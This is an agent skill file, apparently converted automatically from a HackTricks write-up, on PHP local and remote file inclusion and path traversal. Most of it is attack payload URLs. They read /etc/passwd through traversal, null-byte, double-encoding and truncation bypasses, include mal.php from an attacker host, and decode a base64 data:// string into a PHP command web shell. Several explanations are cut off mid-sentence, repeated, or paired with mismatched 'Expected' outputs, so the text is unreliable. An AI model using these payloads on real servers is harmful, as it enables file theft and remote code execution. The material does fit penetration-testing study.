---
id: challenge-file-inclusion-path-traversal-cf914b
name: File Inclusion/Path traversal
description: Remote File Inclusion (RFI): The file is loaded from a remote server (Best: You can write the code and the server will execute it). In php this is disabled by default (allow\_url\_include).\ Local File Inclusion (LFI): The sever loads a local file. The vulnerability occurs when the user can control in some way the file that is going to be load by the server. Vulnerable PHP functions: require, require\_once, include, include\_once A interesting tool to exploit this vulnerability: https://github.com/kurobeats/fimap
category: web
triggers: [file inclusion path traversal, lfi, unknown, file, inclusion, path, traversal]
tools: [curl, python, strings, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-e6a2839c8fa1
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# File Inclusion/Path traversal

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-e6a2839c8fa1.json` (`TECH-13E4389E185FE1A1`)
**Source validation:** `imported`

## When to use

- File Inclusion/Path traversal
- lfi
- Unknown

## Steps

### 1. Basic LFI and bypasses

All the examples are for Local File Inclusion but could be applied to Remote File Inclusion also (page=http://myserver.com/phpshellcode.txt\\/). Documented artifact: http://example.com/index.php?page=../../../etc/passwd

### 2. **Null byte (%00)**

Bypass the append more chars at the end of the provided string (bypass of: $\_GET\['param']."php") This is solved since PHP 5.4 Documented artifact: http://example.com/index.php?page=../../../etc/passwd%00

### 3. **Encoding**

You could use non-standard encondings like double URL encode (and others): Documented artifact: http://example.com/index.php?page=..%252f..%252f..%252fetc%252fpasswd http://example.com/index.php?page=..%c0%af..%c0%af..%c0%afetc%c0%afpasswd http://example.com/index.php?page=%252e%252e%252fetc%252fpasswd http://example.com/index.php?page=%252e%252e%252fetc%252fpasswd%00

### 4. From existent folder

Maybe the back-end is checking the folder path:

```python
http://example.com/index.php?page=utils/scripts/../../../../../etc/passwd
```

### 5. Exploring File System Directories on a Server

The file system of a server can be explored recursively to identify directories, not just files, by employing certain techniques. This process involves determining the directory depth and probing for the existence of specific folders. Below is a detailed method to achieve this: 1. Determine Directory Depth: Ascertain the depth of your current directory by successfully fetching the /etc/passwd file (applicable if the server is Linux-based). An example URL might be structured as follows, indicatin

```bash
http://example.com/index.php?page=../../../etc/passwd # depth of 3
```

**Expected:** Output: The folder private likely does not exist at the specified location.

### 6. Exploring File System Directories on a Server (command 2)

The file system of a server can be explored recursively to identify directories, not just files, by employing certain techniques. This process involves determining the directory depth and probing for the existence of specific folders. Below is a detailed method to achieve this: 1. Determine Directory Depth: Ascertain the depth of your current directory by successfully fetching the /etc/passwd file (applicable if the server is Linux-based). An example URL might be structured as follows, indicatin

```bash
http://example.com/index.php?page=private/../../../../etc/passwd # depth of 3+1=4
```

**Expected:** Output: The folder private likely does not exist at the specified location.

### 7. Exploring File System Directories on a Server (command 3)

The file system of a server can be explored recursively to identify directories, not just files, by employing certain techniques. This process involves determining the directory depth and probing for the existence of specific folders. Below is a detailed method to achieve this: 1. Determine Directory Depth: Ascertain the depth of your current directory by successfully fetching the /etc/passwd file (applicable if the server is Linux-based). An example URL might be structured as follows, indicatin

```bash
http://example.com/index.php?page=../../../var/www/private/../../../etc/passwd
```

**Expected:** Output: The folder private likely does not exist at the specified location.

### 8. **Path Truncation Technique**

Path truncation is a method employed to manipulate file paths in web applications. It's often used to access restricted files by bypassing certain security measures that append additional characters to the end of file paths. The goal is to craft a file path that, once altered by the security measure, still points to the desired file. In PHP, various representations of a file path can be considered equivalent due to the nature of the file system. For instance: /etc/passwd, /etc//passwd, /etc/./pa Documented artifact: http://example.com/index.php?page=a/../../../../../../../../../etc/passwd......[ADD MORE].... http://example.com/index.php?page=a/../../../../../../../../../etc/passwd/././.[ADD MORE]/././.

### 9. **Path Truncation Technique** (command 2)

Path truncation is a method employed to manipulate file paths in web applications. It's often used to access restricted files by bypassing certain security measures that append additional characters to the end of file paths. The goal is to craft a file path that, once altered by the security measure, still points to the desired file. In PHP, various representations of a file path can be considered equivalent due to the nature of the file system. For instance: /etc/passwd, /etc//passwd, /etc/./pa Documented artifact: http://example.com/index.php?page=a/./.[ADD MORE]/etc/passwd http://example.com/index.php?page=a/../../../../[ADD MORE]../../../../../etc/passwd

### 10. Remote File Inclusion

In php this is disable by default because allow_url_include is Off. It must be On for it to work, and in that case you could include a PHP file from your server and get RCE: If for some reason allow_url_include is On, but PHP is filtering access to external webpages, according to this post, you could use for example the data protocol with base64 to decode a b64 PHP code and egt RCE: {% code overflow="wrap" %} {% hint style="info" %} In the previous code, the final +.txt was added because the att

```python
http://example.com/index.php?page=http://atacker.com/mal.php
http://example.com/index.php?page=\\attacker.com\shared\mal.php
```

**Expected:** data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ZWNobyAnU2hlbGwgZG9uZSAhJzsgPz4+txt

### 11. Remote File Inclusion (command 2)

In php this is disable by default because allow_url_include is Off. It must be On for it to work, and in that case you could include a PHP file from your server and get RCE: If for some reason allow_url_include is On, but PHP is filtering access to external webpages, according to this post, you could use for example the data protocol with base64 to decode a b64 PHP code and egt RCE: {% code overflow="wrap" %} {% hint style="info" %} In the previous code, the final +.txt was added because the att Documented artifact: PHP://filter/convert.base64-decode/resource=data://plain/text,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ZWNobyAnU2hlbGwgZG9uZSAhJzsgPz4+.txt

**Expected:** data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ZWNobyAnU2hlbGwgZG9uZSAhJzsgPz4+txt

### 12. Python Root element

In python in a code like this one: If the user passes an absolute path to file_name, the previous path is just removed: It is the intended behaviour according to the docs: If a component is an absolute path, all previous components are thrown away and joining continues from the absolute path component.

```python
# file_name is controlled by a user
os.path.join(os.getcwd(), "public", file_name)
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
